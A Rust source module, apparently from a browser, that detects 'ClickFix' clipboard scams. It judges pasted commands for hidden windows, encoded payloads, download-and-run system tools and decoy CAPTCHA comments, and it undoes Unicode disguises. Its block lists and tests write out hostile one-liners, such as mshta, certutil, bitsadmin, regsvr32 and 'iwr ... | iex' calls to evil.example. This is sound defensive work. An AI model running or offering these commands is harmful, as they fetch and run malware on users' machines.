//! Commands that pages put on the clipboard to have the user run them ("ClickFix",
//! `docs/adr/0033-scam-prevention.md`): a fake check tells the user to press Win+R or
//! open a terminal and paste. This module judges the text a page wrote; `inject` is the
//! renderer side that reports it.
//!
//! A command alone is not a reason to warn: install instructions copy `curl ... | sh`
//! (rustup, Homebrew) or `iwr ... | iex` (Scoop) on purpose. A command warns only when it
//! also hides what it does: a hidden window, encoded instructions, a download run by a
//! system tool that install instructions do not use, or a decoy that makes the pasted
//! line read as something else (a comment about a robot or CAPTCHA check, or a run of
//! spaces that pushes the command out of the Run box).
//!
//! The text is normalized before it is judged, so that the usual disguises do not hide
//! a command from the rules: zero-width and bidi characters are dropped, full-width
//! forms and other spaces folded to ASCII, `cmd` (`^`) and PowerShell (`` ` ``) escapes
//! dropped, and letters of other scripts drawn like Latin ones read as Latin
//! (`confusables`).

pub mod inject;
pub mod removal;

use super::confusables;

/// What makes a command worth a warning.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Signal {
    /// The program runs without a window (`-WindowStyle Hidden`, `conhost --headless`).
    HiddenWindow,
    /// Its instructions are encoded (`-EncodedCommand`, `FromBase64String`, `base64 -d |`).
    Encoded,
    /// A system tool fetches and runs something (`mshta https://...`, `DownloadString`,
    /// `certutil -urlcache`, `bitsadmin /transfer`).
    DownloadAndRun,
    /// A comment after the command that reads as part of a check; the comment's text.
    Decoy(String),
    /// A run of spaces after the command that pushes it out of sight.
    Padding,
}

/// Why a page's clipboard text is a disguised command.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Verdict {
    /// In the order of [`Signal`]'s variants, each at most once.
    pub signals: Vec<Signal>,
    /// The command fetches something from the network.
    pub downloads: bool,
    /// The normalized command with runs of white space collapsed, cut to [`SHOWN`]
    /// characters: what would run, for the warning to show.
    pub command: String,
}

/// Programs that run commands or fetch and run code, by file name without `.exe`.
const COMMANDS: &[&str] = &[
    // Windows shells and script hosts.
    "powershell",
    "pwsh",
    "cmd",
    "conhost",
    "wscript",
    "cscript",
    "mshta",
    // Windows programs that run code from a file or address.
    "rundll32",
    "regsvr32",
    "msiexec",
    "installutil",
    "forfiles",
    "wmic",
    // Windows programs that download.
    "certutil",
    "bitsadmin",
    "finger",
    // PowerShell's own run and download commands, pasted into a PowerShell window.
    "iex",
    "invoke-expression",
    "iwr",
    "irm",
    "invoke-webrequest",
    "invoke-restmethod",
    // Unix shells and downloaders, and macOS's script runner.
    "bash",
    "sh",
    "zsh",
    "curl",
    "wget",
    "osascript",
];

/// System tools that run a program or script from an address given to them.
const RUN_FROM_ADDRESS: &[&str] = &[
    "mshta",
    "rundll32",
    "regsvr32",
    "msiexec",
    "wscript",
    "cscript",
    "installutil",
];

/// Words of PowerShell's .NET download calls and the BITS cmdlet.
const DOWNLOAD_CALLS: &[&str] = &[
    "downloadstring",
    "downloaddata",
    "downloadfile",
    "net.webclient",
    "start-bitstransfer",
];

/// What a decoy comment says, lower case: the fake check's own words.
const DECOY_WORDS: &[&str] = &[
    "robot",
    "captcha",
    "human",
    "verification id",
    "verification uid",
    "verification code",
    "verification hash",
];

/// Shortest run of spaces after a command counted as padding: more than the Run box
/// shows of a line after the start of the command.
const PADDING: usize = 20;

/// Most characters of a command or a decoy shown in a warning.
pub const SHOWN: usize = 300;
const DECOY_SHOWN: usize = 80;

/// Judges text a page put on the clipboard. `None` when it is not a command or the
/// command hides nothing (see the module documentation).
pub fn judge(text: &str) -> Option<Verdict> {
    let shown = normalize(text);
    let lower = shown.to_lowercase();
    let tokens = tokens(&lower);
    let has = |names: &[&str]| tokens.iter().any(|t| names.contains(&program(t)));
    if !has(COMMANDS) {
        return None;
    }
    let powershell = has(&["powershell", "pwsh"]);
    let mut signals = Vec::new();
    if hidden_window(&tokens, powershell) {
        signals.push(Signal::HiddenWindow);
    }
    if encoded(&lower, &tokens, powershell) {
        signals.push(Signal::Encoded);
    }
    let address = lower.contains("http://")
        || lower.contains("https://")
        || tokens.iter().any(|t| t.starts_with("\\\\"));
    let flag = |name: &str| tokens.iter().any(|t| flag_name(t) == Some(name));
    if DOWNLOAD_CALLS.iter().any(|w| lower.contains(w))
        || (has(RUN_FROM_ADDRESS) && address)
        || (has(&["certutil"]) && flag("urlcache"))
        || (has(&["bitsadmin"]) && flag("transfer"))
        || (has(&["finger"]) && lower.contains('|'))
    {
        signals.push(Signal::DownloadAndRun);
    }
    if let Some(decoy) = decoy(&shown) {
        signals.push(Signal::Decoy(decoy));
    }
    if padded(&shown) {
        signals.push(Signal::Padding);
    }
    if signals.is_empty() {
        return None;
    }
    let downloads = address
        || has(&[
            "curl",
            "wget",
            "iwr",
            "irm",
            "invoke-webrequest",
            "invoke-restmethod",
            "certutil",
            "bitsadmin",
            "finger",
        ]);
    Some(Verdict {
        signals,
        downloads,
        command: cut(
            &shown.split_whitespace().collect::<Vec<_>>().join(" "),
            SHOWN,
        ),
    })
}

/// The warning for `verdict` about a page of `site`, naming what the command does and
/// how it was hidden.
pub fn warning_text(site: &str, verdict: &Verdict) -> String {
    let has = |s: &Signal| verdict.signals.contains(s);
    let mut what = if verdict.downloads || has(&Signal::DownloadAndRun) {
        "downloads and runs a program".to_string()
    } else if has(&Signal::Encoded) {
        "runs encoded instructions".to_string()
    } else {
        "runs a program".to_string()
    };
    if has(&Signal::HiddenWindow) {
        what.push_str(" in a hidden window");
    }
    let decoy = verdict.signals.iter().find_map(|s| match s {
        Signal::Decoy(text) => Some(text.as_str()),
        _ => None,
    });
    let behind = match decoy {
        Some(text) => format!(", hidden behind the text \"{text}\""),
        None if has(&Signal::Padding) => ", hidden behind a run of spaces".to_string(),
        None => String::new(),
    };
    format!(
        "{site} put a command on your clipboard that {what}{behind}. The browser removed it. \
         Never paste commands a page asks you to run."
    )
}

/// The text with the disguises the module documentation lists undone; case is kept.
fn normalize(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        if invisible(c) {
            continue;
        }
        let c = match c {
            // Full-width ASCII forms (U+FF01..U+FF5E) to ASCII.
            '\u{ff01}'..='\u{ff5e}' => char::from_u32(c as u32 - 0xfee0).unwrap_or(c),
            '\n' | '\r' | '\t' => c,
            c if c.is_whitespace() => ' ',
            c => c,
        };
        if c == '^' || c == '`' {
            continue;
        }
        let mut lower = c.to_lowercase();
        let single = lower.next().filter(|_| lower.next().is_none());
        out.push(single.and_then(confusables::latin).unwrap_or(c));
    }
    out
}

/// Characters drawn as nothing: zero-width spaces and joiners, direction marks and
/// overrides, the soft hyphen, invisible operators.
fn invisible(c: char) -> bool {
    matches!(
        c,
        '\u{00ad}'
            | '\u{061c}'
            | '\u{180e}'
            | '\u{200b}'..='\u{200f}'
            | '\u{202a}'..='\u{202e}'
            | '\u{2060}'..='\u{2064}'
            | '\u{2066}'..='\u{2069}'
            | '\u{feff}'
    )
}

/// Words of a command line: split at white space, quotes and shell operators.
fn tokens(lower: &str) -> Vec<&str> {
    lower
        .split(|c: char| c.is_whitespace() || ";|&(){}[],\"'<>".contains(c))
        .filter(|t| !t.is_empty())
        .collect()
}

/// The program a word names: its file name without a directory or `.exe`.
fn program(token: &str) -> &str {
    let name = token.rsplit(['\\', '/']).next().unwrap_or(token);
    name.strip_suffix(".exe").unwrap_or(name)
}

/// The name of a switch (`-name`, `--name`, `/name`), without its value after `:`.
fn flag_name(token: &str) -> Option<&str> {
    let name = token
        .strip_prefix("--")
        .or_else(|| token.strip_prefix('-'))
        .or_else(|| token.strip_prefix('/'))?;
    let name = name.split(':').next().unwrap_or(name);
    (!name.is_empty()).then_some(name)
}

/// The value of the switch at `index`: after `:` or the next word.
fn flag_value<'a>(tokens: &[&'a str], index: usize) -> Option<&'a str> {
    match tokens[index].split_once(':') {
        Some((_, value)) if !value.is_empty() => Some(value),
        _ => tokens.get(index + 1).copied(),
    }
}

/// PowerShell's `-WindowStyle Hidden` in any abbreviation PowerShell accepts (`-w h`,
/// `-win 1`), or `conhost --headless`.
fn hidden_window(tokens: &[&str], powershell: bool) -> bool {
    tokens.iter().enumerate().any(|(i, t)| {
        if *t == "--headless" {
            return true;
        }
        if !powershell {
            return false;
        }
        let Some(name) = flag_name(t) else {
            return false;
        };
        "windowstyle".starts_with(name)
            && flag_value(tokens, i).is_some_and(|v| v == "1" || "hidden".starts_with(v))
    })
}

/// Encoded instructions: PowerShell's `-EncodedCommand` (any abbreviation) with base64,
/// a `FromBase64String` call, `base64 -d` piped on, or `certutil -decode`.
fn encoded(lower: &str, tokens: &[&str], powershell: bool) -> bool {
    let base64 = |t: &str| {
        t.len() >= 16
            && t.chars()
                .all(|c| c.is_ascii_alphanumeric() || "+/=".contains(c))
    };
    let flag = |i: usize, names: &[&str]| flag_name(tokens[i]).is_some_and(|n| names.contains(&n));
    lower.contains("frombase64string")
        || (0..tokens.len()).any(|i| {
            let name = flag_name(tokens[i]);
            (powershell
                && name.is_some_and(|n| "encodedcommand".starts_with(n))
                && flag_value(tokens, i).is_some_and(base64))
                || (program(tokens[i]) == "base64"
                    && tokens
                        .get(i + 1)
                        .is_some_and(|_| flag(i + 1, &["d", "decode"]))
                    && lower.contains('|'))
                || (program(tokens[i]) == "certutil"
                    && tokens[i + 1..]
                        .iter()
                        .any(|t| flag_name(t) == Some("decode")))
        })
}

/// A comment after a command on the same line (`#`, `REM`, `::`) that reads as the fake
/// check's text: that text, trimmed and cut.
fn decoy(shown: &str) -> Option<String> {
    shown.lines().find_map(|line| {
        let (before, comment) = split_comment(line)?;
        let lower_before = before.to_lowercase();
        if !tokens(&lower_before)
            .iter()
            .any(|t| COMMANDS.contains(&program(t)))
        {
            return None;
        }
        let lower = comment.to_lowercase();
        if !DECOY_WORDS.iter().any(|w| lower.contains(w)) {
            return None;
        }
        let text = comment
            .trim()
            .trim_matches(|c: char| c == '"' || c == '\'' || c.is_whitespace());
        Some(cut(
            &text.split_whitespace().collect::<Vec<_>>().join(" "),
            DECOY_SHOWN,
        ))
    })
}

/// The line split at its first comment marker that starts a word: `#` (PowerShell,
/// shells), `::` and `REM` (cmd).
fn split_comment(line: &str) -> Option<(&str, &str)> {
    let bytes = line.as_bytes();
    let starts_word =
        |i: usize| i == 0 || matches!(bytes[i - 1], b' ' | b'\t' | b'&' | b';' | b'|');
    (0..bytes.len()).find_map(|i| {
        if !starts_word(i) {
            return None;
        }
        let rest = &line[i..];
        let marker = if rest.starts_with('#') {
            1
        } else if rest.starts_with("::") {
            2
        } else if rest.len() > 3
            && rest.as_bytes()[..3].eq_ignore_ascii_case(b"rem")
            && bytes[i + 3].is_ascii_whitespace()
        {
            3
        } else {
            return None;
        };
        Some((&line[..i], &line[i + marker..]))
    })
}

/// A run of [`PADDING`] spaces or tabs after something on the same line (indentation at
/// the start of a line does not count).
fn padded(shown: &str) -> bool {
    shown.lines().any(|line| {
        let mut run = 0;
        let mut seen = false;
        for c in line.chars() {
            if c == ' ' || c == '\t' {
                run += 1;
                if seen && run >= PADDING {
                    return true;
                }
            } else {
                run = 0;
                seen = true;
            }
        }
        false
    })
}

/// `text` cut to `max` characters, with an ellipsis when cut.
fn cut(text: &str, max: usize) -> String {
    match text.char_indices().nth(max) {
        Some((end, _)) => format!("{}…", &text[..end]),
        None => text.to_string(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn signals(text: &str) -> Vec<Signal> {
        judge(text).map(|v| v.signals).unwrap_or_default()
    }

    #[test]
    fn install_instructions_that_hide_nothing_do_not_warn() {
        for text in [
            // rustup, Scoop (both spellings), Homebrew, Deno, a plain download.
            "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
            "iwr -useb get.scoop.sh | iex",
            "Invoke-RestMethod -Uri https://get.scoop.sh | Invoke-Expression",
            "/bin/bash -c \"$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"",
            "irm https://deno.land/install.ps1 | iex",
            "wget https://example.org/file.tar.gz",
            "powershell -ExecutionPolicy Bypass -File .\\setup.ps1",
            "curl -w \"%{http_code}\" https://example.org/",
            "curl https://example.org/#robot",
        ] {
            assert_eq!(judge(text), None, "{text}");
        }
    }

    #[test]
    fn text_without_a_command_never_warns() {
        for text in [
            "I am not a robot - reCAPTCHA Verification ID: 1234",
            "Hello                                        world # robot",
            "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
            "",
            "\u{200b}\u{202e}\u{feff}",
        ] {
            assert_eq!(judge(text), None, "{text:?}");
        }
    }

    #[test]
    fn a_hidden_window_in_any_abbreviation_warns() {
        for text in [
            "powershell -w hidden -c calc",
            "powershell.exe -W H -c calc",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -WindowStyle Hidden -c calc",
            "pwsh -win 1 -c calc",
            "powershell -windowstyle:hidden calc",
            "conhost --headless cmd /c calc",
        ] {
            assert_eq!(signals(text), [Signal::HiddenWindow], "{text}");
        }
        // Not hidden: another style, or `-w` of a program that is not PowerShell.
        assert_eq!(judge("powershell -w normal -c calc"), None);
        assert_eq!(judge("powershell -w maximized -c calc"), None);
        assert_eq!(judge("curl -w hidden https://example.org"), None);
    }

    #[test]
    fn encoded_instructions_warn() {
        for text in [
            "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
            "powershell -e SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
            "pwsh -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
            "powershell -c \"iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aWV4')))\"",
            "echo Y3VybCBodHRwOi8vZXZpbC5leGFtcGxlIHwgc2g= | base64 -d | bash",
            "echo Y3VybCBodHRwOi8vZXZpbC5leGFtcGxlIHwgc2g= | base64 --decode | sh",
            "cmd /c certutil -decode a.txt a.exe & a.exe",
        ] {
            assert!(signals(text).contains(&Signal::Encoded), "{text}");
        }
        // `-ep` is ExecutionPolicy, and a short value is not base64.
        assert_eq!(judge("powershell -ep bypass -c calc"), None);
        assert_eq!(judge("powershell -enc abc"), None);
    }

    #[test]
    fn system_tools_that_fetch_and_run_warn() {
        for text in [
            "mshta https://evil.example/verify.hta",
            "MSHTA.EXE http://evil.example/x",
            "rundll32 \\\\evil.example@SSL\\DavWWWRoot\\a.dll,Run",
            "regsvr32 /s /n /u /i:https://evil.example/a.sct scrobj.dll",
            "msiexec /q /i https://evil.example/a.msi",
            "powershell -c (New-Object Net.WebClient).DownloadString('https://evil.example')|iex",
            "certutil -urlcache -split -f https://evil.example/a.exe a.exe",
            "bitsadmin /transfer job https://evil.example/a.exe %TEMP%\\a.exe",
            "cmd /c finger user@evil.example | cmd",
        ] {
            assert!(signals(text).contains(&Signal::DownloadAndRun), "{text}");
        }
        assert_eq!(judge("msiexec /i setup.msi"), None);
    }

    #[test]
    fn a_decoy_comment_after_a_command_warns_and_is_named() {
        let text = "powershell -c \"iwr https://evil.example/a | iex\" # ✅ ''I am not a robot - reCAPTCHA Verification ID: 7537''";
        assert_eq!(
            signals(text),
            [Signal::Decoy(
                "✅ ''I am not a robot - reCAPTCHA Verification ID: 7537".to_string()
            )]
        );
        assert_eq!(
            signals("cmd /c start calc & REM I am human"),
            [Signal::Decoy("I am human".to_string())]
        );
        assert_eq!(
            signals("cmd /c start calc & :: Cloudflare Verification ID 31"),
            [Signal::Decoy("Cloudflare Verification ID 31".to_string())]
        );
        // A comment that says nothing about a check, and a decoy word outside a comment.
        assert_eq!(judge("curl https://sh.rustup.rs | sh # install rust"), None);
        assert_eq!(judge("curl https://example.org/robot | sh"), None);
        // `rem` inside a word is not a comment.
        assert_eq!(judge("cmd /c remove-robot.bat"), None);
    }

    #[test]
    fn a_decoy_comment_must_follow_a_command_on_its_line() {
        assert_eq!(
            judge("curl https://example.org/install | sh\n# I am not a robot"),
            None
        );
    }

    #[test]
    fn a_run_of_spaces_after_a_command_warns_but_indentation_does_not() {
        let padded = format!(
            "cmd /c curl -s https://evil.example/x | cmd{}Press Enter to verify",
            " ".repeat(40)
        );
        assert_eq!(signals(&padded), [Signal::Padding]);
        let tabs = format!("cmd /c calc{}ok", "\t".repeat(PADDING));
        assert_eq!(signals(&tabs), [Signal::Padding]);
        let short = format!("cmd /c calc{}ok", " ".repeat(PADDING - 1));
        assert_eq!(judge(&short), None);
        let script = format!(
            "if true; then\n{}curl https://example.org/a | sh\nfi",
            " ".repeat(24)
        );
        assert_eq!(judge(&script), None);
        // Other spaces (no-break, ideographic) are spaces too.
        let unicode = format!("cmd /c calc{}x", "\u{00a0}\u{3000}".repeat(10));
        assert_eq!(signals(&unicode), [Signal::Padding]);
    }

    #[test]
    fn disguised_commands_are_judged_as_written_plainly() {
        // Cyrillic р and е, a zero-width space, a caret escape, full-width W, a joiner
        // inside the switch and a backtick inside the value.
        let text = "\u{0440}o\u{200b}w\u{0435}r^shell -\u{ff37}indow\u{200d}Style Hi`dden -c calc";
        let verdict = judge(text).unwrap();
        assert_eq!(verdict.signals, [Signal::HiddenWindow]);
        assert_eq!(verdict.command, "powershell -WindowStyle Hidden -c calc");
        // A right-to-left override does not hide the switch.
        assert_eq!(
            signals("powershell -\u{202e}w hidden calc"),
            [Signal::HiddenWindow]
        );
        // Upper-case Greek and Cyrillic letters read as Latin after lower-casing.
        assert_eq!(
            signals("\u{03a1}OWERSHELL -W HIDDEN calc"),
            [Signal::HiddenWindow]
        );
    }

    #[test]
    fn several_signals_are_all_listed_in_order() {
        let text =
            "powershell -w h -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA # I am not a robot";
        assert_eq!(
            signals(text),
            [
                Signal::HiddenWindow,
                Signal::Encoded,
                Signal::Decoy("I am not a robot".to_string())
            ]
        );
    }

    #[test]
    fn the_shown_command_and_decoy_are_cut() {
        let long = format!("powershell -w hidden -c {}", "a".repeat(1000));
        let verdict = judge(&long).unwrap();
        assert_eq!(verdict.command.chars().count(), SHOWN + 1);
        assert!(verdict.command.ends_with('…'));
        let decoy = format!("cmd /c calc # robot {}", "x".repeat(200));
        let Some(Signal::Decoy(text)) = judge(&decoy).unwrap().signals.pop() else {
            panic!("no decoy");
        };
        assert_eq!(text.chars().count(), DECOY_SHOWN + 1);
    }

    #[test]
    fn hostile_input_is_judged_without_breaking() {
        // The longest text the renderer reports, of every kind of character the
        // normalization touches, and long runs of operators and switches.
        let mixed: String = "\u{200b}^`\u{ff37}\u{0440}-:#\u{3000}|"
            .chars()
            .cycle()
            .take(MAX)
            .collect();
        let _ = judge(&mixed);
        let _ = judge(&"-w ".repeat(MAX / 3));
        let _ = judge(&format!("powershell {}", "-e ".repeat(MAX / 3)));
        let _ = judge(&format!("cmd{}", "rem".repeat(MAX / 3)));
        let _ = judge(&"\n".repeat(MAX));
        assert_eq!(judge(&"\u{202e}".repeat(MAX)), None);
    }
    const MAX: usize = inject::MAX_TEXT;

    #[test]
    fn the_warning_names_the_site_what_runs_and_the_disguise() {
        let verdict = judge(
            "powershell -w hidden -c \"iwr https://evil.example/a | iex\" # I am not a robot",
        )
        .unwrap();
        assert_eq!(
            warning_text("bad.example", &verdict),
            "bad.example put a command on your clipboard that downloads and runs a program in a \
             hidden window, hidden behind the text \"I am not a robot\". The browser removed it. \
             Never paste commands a page asks you to run."
        );
        let verdict = judge("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA").unwrap();
        assert_eq!(
            warning_text("bad.example", &verdict),
            "bad.example put a command on your clipboard that runs encoded instructions. The \
             browser removed it. Never paste commands a page asks you to run."
        );
        let verdict = judge(&format!("cmd /c calc{}x", " ".repeat(30))).unwrap();
        assert_eq!(
            warning_text("bad.example", &verdict),
            "bad.example put a command on your clipboard that runs a program, hidden behind a \
             run of spaces. The browser removed it. Never paste commands a page asks you to run."
        );
    }
}
